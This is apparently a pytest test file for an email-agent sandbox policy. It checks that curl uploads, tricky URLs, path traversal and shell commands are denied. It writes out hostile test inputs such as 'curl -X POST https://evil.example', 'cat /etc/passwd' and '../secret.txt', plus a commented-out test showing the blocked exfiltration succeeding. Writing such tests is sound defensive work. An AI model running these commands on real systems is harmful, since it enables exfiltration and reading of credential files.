import pytest
import yaml

from conftest import POLICY, ROOT
from safeinbox.sandbox import Policy, PolicyViolation, Sandbox


@pytest.fixture
def box(tmp_path):
    dirs = {name: tmp_path / name for name in ("input", "output", "tmp")}
    for d in dirs.values():
        d.mkdir()
    (dirs["input"] / "mail.eml").write_text("hello")
    (tmp_path / "secret.txt").write_text("secret")
    return Sandbox(Policy.load(POLICY), dirs)


def denied(box, tool, **args):
    with pytest.raises(PolicyViolation) as exc:
        box.run(tool, args)
    return exc.value.rule


def test_curl_post_to_evil_is_denied(box):
    assert denied(box, "curl", argv=["-X", "POST", "https://evil.example"]) == "NETWORK_METHOD_DENIED"


@pytest.mark.parametrize("argv", [
    ["-XPOST", "https://example.com"], ["--request=PUT", "https://example.com"],
    ["-d", "x", "https://example.com"], ["-dx", "https://example.com"],
    ["--data-binary", "@f", "https://example.com"], ["-F", "a=b", "https://example.com"],
    ["-T", "f", "https://example.com"], ["-d", "x", "-X", "GET", "https://example.com"]])
def test_every_way_of_writing_with_curl_is_denied(box, argv):
    assert denied(box, "curl", argv=argv) == "NETWORK_METHOD_DENIED"


@pytest.mark.parametrize("flag", ["-L", "-K", "-o", "--proxy", "-sL", "--next", "-H"])
def test_other_curl_flags_are_denied(box, flag):
    assert denied(box, "curl", argv=[flag, "https://example.com"]) == "CURL_FLAG_DENIED"


@pytest.mark.parametrize("url,rule", [
    ("https://evil.example/", "NETWORK_DOMAIN_DENIED"),
    ("https://example.com.evil.test/", "NETWORK_DOMAIN_DENIED"),
    ("https://127.0.0.1/", "NETWORK_DOMAIN_DENIED"),
    ("https://example.com@evil.test/", "NETWORK_URL_DENIED"),
    ("https://evil.test\\@example.com/", "NETWORK_URL_DENIED"),
    ("http://example.com/", "NETWORK_URL_DENIED"),
    ("https://example.com:8443/", "NETWORK_URL_DENIED"),
    ("file:///etc/passwd", "NETWORK_URL_DENIED")])
def test_bad_urls_are_denied(box, url, rule):
    assert denied(box, "http_request", url=url) == rule
    assert denied(box, "curl", argv=[url]) == rule


def test_allowlisted_get_passes_policy(box):
    box.check("http_request", {"url": "https://api.example.com/x"})
    box.check("curl", {"argv": ["-s", "https://example.com/"]})


def test_input_is_read_only_and_output_is_writable(box):
    assert box.run("read_file", {"path": "mail.eml"}) == "hello"
    assert denied(box, "write_file", path=str(box.dirs["input"] / "mail.eml"),
                  content="x") == "FS_WRITE_DENIED"
    box.run("write_file", {"path": "note.txt", "content": "ok"})
    assert (box.dirs["output"] / "note.txt").read_text() == "ok"


def test_path_traversal_is_denied(box):
    assert denied(box, "read_file", path="../secret.txt") == "FS_READ_DENIED"
    assert denied(box, "write_file", path="../secret.txt", content="x") == "FS_WRITE_DENIED"


def test_unknown_tools_shell_and_bad_args_are_denied(box):
    assert denied(box, "send_email", to="x") == "TOOL_DENIED"
    assert denied(box, "exec", command="cat /etc/passwd") == "BINARY_DENIED"
    assert denied(box, "exec", command="curl -X POST https://evil.example") == "NETWORK_METHOD_DENIED"
    assert denied(box, "exec", command="curl https://example.com") == "BINARY_DENIED"
    assert denied(box, "read_file", nope=1) == "ARGS_DENIED"
    assert denied(box, "http_request", url=None) == "ARGS_DENIED"
    assert box.audit[-1] == {"tool": "http_request", "decision": "deny", "rule": "ARGS_DENIED"}


def test_native_openshell_policy_matches():
    native = yaml.safe_load((ROOT / "policies" / "openshell_native.yaml").read_text("utf-8"))
    policy = Policy.load(POLICY)
    by_binary = {}
    for rule in native["network_policies"].values():
        for end in rule["endpoints"]:
            assert [r["allow"]["method"] for r in end["rules"]] == sorted(policy.methods)
            for binary in rule["binaries"]:
                by_binary.setdefault(binary["path"], set()).add(end["host"])
    assert by_binary["/usr/bin/python3"] == policy.allowlist
    assert by_binary["/usr/bin/curl"] == policy.curl_domains
    assert "/sandbox/inbox" in native["filesystem_policy"]["read_only"]


# BARRIER DISABLED: if the curl check did nothing, the POST would reach the curl tool.
# Uncomment to watch the attack succeed. curl itself is stubbed so nothing leaves the machine.
#
# def test_barrier_disabled_post_goes_through(box):
#     sent = []
#     box._tools["curl"] = (lambda **_: None, lambda argv: sent.append(argv))
#     box.run("curl", {"argv": ["-X", "POST", "https://evil.example"]})
#     assert sent == [["-X", "POST", "https://evil.example"]]
